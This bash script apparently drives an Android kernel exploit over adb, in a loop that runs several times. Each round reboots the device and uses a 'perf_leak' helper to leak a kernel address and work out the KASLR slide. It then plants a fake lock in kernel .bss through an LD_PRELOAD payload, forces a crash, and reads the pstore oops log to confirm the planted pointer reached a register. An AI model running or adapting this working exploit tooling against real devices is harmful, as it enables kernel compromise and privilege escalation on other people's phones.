#!/bin/bash
# Fire with q[7] = page-crossing fake lock (last mapped .bss page + 0xfe0):
#   *(A)==0 so step [5] trylock succeeds, *(A+0x20) unmapped so step [6]
#   faults and dumps x19(task)/x21(lock)/x25(waiter).
# Report the oops and whether x21 == the planted A (stamp landed).
S="${S:?serial}"
N=${N:-5}
A="timeout 12 adb -s $S"
wait_dev() { for _ in $(seq 1 50); do $A shell true >/dev/null 2>&1 && return 0; sleep 5; done; return 1; }
for r in $(seq 1 "$N"); do
  $A reboot >/dev/null 2>&1
  wait_dev || { echo "r$r nodev"; continue; }
  sleep 8
  ip=""
  for _ in $(seq 1 8); do
    ip=$($A shell "/data/local/tmp/perf_leak 200" 2>/dev/null | grep -E '^IP id=21' | head -1 | sed -E 's/.*ip=//' | tr -d '\r')
    [ -n "$ip" ] && break; sleep 4
  done
  [ -n "$ip" ] || { echo "r$r noip"; continue; }
  sl=$(python3 -c "print('%x' % (0x$ip - 0xffffff800808c148))")
  LK=$(python3 -c "print('%x' % (0xffffff800c14afe0 + 0x$sl))")
  $A shell "cd /data/local/tmp && env GHOSTLOCK_SLIDE=$sl GHOSTLOCK_PAYLOAD=1 GHOSTLOCK_LOCK=$LK \
      LD_PRELOAD=/data/local/tmp/preload.so timeout -s KILL 8 id </dev/null >/dev/null 2>&1" >/dev/null 2>&1
  sleep 4
  wait_dev >/dev/null 2>&1
  O=$($A shell "grep -A26 'Unable to handle' /sys/fs/pstore/console-ramoops-0 2>/dev/null | head -28" | tr 'a-z' 'A-Z')
  addr=$(echo "$O" | grep -oE 'ADDRESS [0-9A-F]+' | head -1)
  pc=$(echo "$O" | grep -oE 'PC : [A-Z0-9_+/]+' | head -1)
  x21=$(echo "$O" | grep -oE 'X21: [0-9A-F]+' | head -1)
  x25=$(echo "$O" | grep -oE 'X25: [0-9A-F]+' | head -1)
  hit=no; echo "$x21" | grep -qi "${LK#0x}" && hit=YES
  echo "r$r slide=$sl LK=$LK | $addr | $pc | $x21 | $x25 | planted_used=$hit"
done
